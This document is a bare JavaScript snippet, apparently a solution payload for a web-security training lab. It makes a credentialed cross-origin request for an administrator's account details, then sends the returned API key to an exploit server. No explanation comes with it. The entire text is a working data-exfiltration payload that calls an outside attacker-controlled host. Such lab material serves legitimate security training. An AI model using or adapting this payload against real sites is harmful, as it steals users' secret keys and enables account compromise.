fetch('https://0a06000e03ad45b7812e1ba900ed0003.web-security-academy.net/accountDetails?id=administrator',{credentials:'include'})
.then(r=>r.json())
.then(d=>fetch('https://exploit-0a6c00ea03e547398127cf0c01a6001c.exploit-server.net/exfil?key='+encodeURIComponent(d.apikey)));
